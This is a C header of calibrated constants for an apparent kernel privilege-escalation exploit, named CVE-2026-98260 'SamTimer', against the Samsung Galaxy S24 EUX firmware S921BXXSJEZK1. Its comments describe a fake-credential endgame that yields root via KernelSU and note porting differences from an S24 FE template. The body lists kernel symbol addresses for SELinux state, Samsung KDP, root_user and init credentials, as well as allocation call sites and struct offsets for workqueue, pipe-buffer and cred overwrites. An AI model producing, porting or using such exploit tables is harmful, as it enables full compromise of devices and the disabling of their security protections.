/*
 * offsets.h -- per-build constants for the CVE-2026-98260 (SamTimer) payload.
 *
 * Device: Samsung Galaxy S24 (SM-S921B / e1s / Exynos 2400 / EUX)
 * Kernel: 6.1.162-android14-11  (release has NO "-<build>-ab<suffix>" part)
 * Firmware: S921BXXSJEZK1 (One UI 9.0, security patch 2026-11)
 * Source: boot.img of the AP package, built 2026-11-10 (clang 17.0.2)
 *
 * Calibrated on-device: the "fake" (full-capability fake-cred) endgame
 * reaches KSU_LOADED with the KernelSU 32525 module (verified multiple
 * times).  See docs/port-98260-S921BXXSJEZK1.md for the full recipe.
 *
 * IMPORTANT: these constants are calibrated for the EUX (European) S921B
 * only.  A different region reporting the same S921BXXSJEZK1 build tag can
 * ship a different kernel binary with different symbol addresses (see
 * AGENTS.md: same build tag, different region = do not mix payloads).  Do
 * not reuse this table for another region without re-deriving it; the app
 * must fail closed (region-gate) before offering this target.
 *
 * Derivation: vmlinux-to-elf over the boot.img kernel (kallsyms) for symbol
 * addresses, llvm-objdump for the three kmem_cache_alloc call sites, and a
 * BTF dump for every struct size/offset below.
 *
 * Notable differences from the S24 FE (S721BXXUEEZIF) template:
 *   - WQ_DFL_PWQ_OFF is 0xb0 here (workqueue_struct.name is a pointer and
 *     Samsung's wq_dev member exists), NOT 0x110.  BTF-verified.
 *   - 8 of 11 symbol addresses are byte-identical to the FE build (same
 *     kernel family); UMH_EXEC_WORK_STATIC, ANON_PIPE_BUF_OPS_STATIC and
 *     KDP_ENABLE_STATIC shifted slightly.
 *   - The three kmem_cache_alloc sites: do_timer_create+0xa8 (call at
 *     +0xa4), prepare_creds+0x1c, dup_task_struct+0x50.
 */
#ifndef OFFSETS_H_E1S
#define OFFSETS_H_E1S

/* do_timer_create: bl kmem_cache_alloc @ ...194ff8 -> return ...194ffc */
#define STATIC_TIMER_SITE        0xffffffc008194ffcULL
#define TIMER_SITE_LOW21         0x194ffcULL
#define TIMER_ALLOC              0x108ULL   /* sizeof(k_itimer), BTF */

/* cred: kmem_cache_alloc in prepare_creds @ ...0e5e88 -> ...0e5e8c */
#define CRED_SITE_STATIC         0xffffffc0080e5e8cULL
#define CRED_REQ                 0xb0ULL    /* sizeof(cred), BTF */
#define CRED_ALLOC               0xc0ULL    /* HWCACHE_ALIGN */
#define CRED_ALLOC_KDP           0xd0ULL    /* KDP-tracked cred slab (empirical) */

/* task_struct: kmem_cache_alloc_node in dup_task_struct @ ...0acb78 -> ...0acb7c */
#define TASK_SITE_STATIC         0xffffffc0080acb7cULL
#define TASK_ALLOC_LOW21         0xacb7cULL
#define TASK_ALLOC_BYTES         0x12c0ULL  /* sizeof(task_struct), BTF */

/* kallsyms (link-time) */
#define SELINUX_STATE_STATIC     0xffffffc00a5ea4a8ULL
#define PANIC_ON_WARN_STATIC     0xffffffc00a2eac00ULL
#define KDP_ENABLE_STATIC        0xffffffc0097eef18ULL
#define SYSTEM_UNBOUND_WQ_STATIC 0xffffffc00a2eac58ULL
#define UMH_EXEC_WORK_STATIC     0xffffffc0080d45a0ULL
#define ANON_PIPE_BUF_OPS_STATIC 0xffffffc00921ead0ULL
#define CREDS_FAST_HASH_STATIC   0xffffffc00a66e9f8ULL
#define ROOT_USER_STATIC         0xffffffc00a310a00ULL
#define INIT_USER_NS_STATIC      0xffffffc00a310770ULL
#define INIT_UCOUNTS_STATIC      0xffffffc00a3121d8ULL
#define INIT_GROUPS_STATIC       0xffffffc00a311d20ULL

/* VA layout (39-bit VA; identical to the FE/e3q 6.1.162 family) */
#define KERNEL_VA_BASE           0xffffffc008000000ULL
#define KERNEL_PHYS_LOAD         0xa8000000ULL
#define LINEAR_MAP_BASE          0xffffff7f80000000ULL
#define VMEMMAP_BASE             0xfffffffe00000000ULL
#define MEMSTART_ADDR            0x80000000ULL

/* struct field offsets (BTF-verified for this build) */
#define STRUCT_PAGE_SIZE         0x40ULL
#define PIPE_INFO_BUF_OFF        0xa8
#define PIPE_BUF_FAKE_OFF        0x28
#define WQ_DFL_PWQ_OFF           0xb0   /* NOT 0x110 like e3q/FE */
#define PWQ_POOL_OFF             0x00
#define PWQ_WQ_OFF               0x08
#define PWQ_WORK_COLOR_OFF       0x10
#define PWQ_NR_IN_FLIGHT_OFF     0x1c
#define PWQ_NR_ACTIVE_OFF        0x5c
#define PWQ_MAX_ACTIVE_OFF       0x60
#define POOL_WORKLIST_OFF        0x28
#define WORK_DATA_OFF            0x00
#define WORK_ENTRY_OFF           0x08
#define WORK_FUNC_OFF            0x18
#define OFF_TASK_CRED            0x838ULL
#define CRED_UID_OFF             0x4ULL
#define CRED_SECUREBITS_OFF      0x24ULL
#define FULLCAP                  0x1ffffffffffULL

/* safe_unlink (park_forever zombie cleanup) constants, BTF-verified */
#define OFF_KITIMER_IT_SIGNAL           0x60ULL
#define OFF_SIGNAL_POSIX_CPUTIMERS      0x120ULL
#define POSIX_CPUTIMER_BASE_STRIDE      0x18ULL
#define POSIX_CPUTIMER_BASE_TQHEAD      0x8ULL

#define SELINUX_BLOB_OFF         0x0ULL
#define SELINUX_SID_KERNEL       1U

#endif
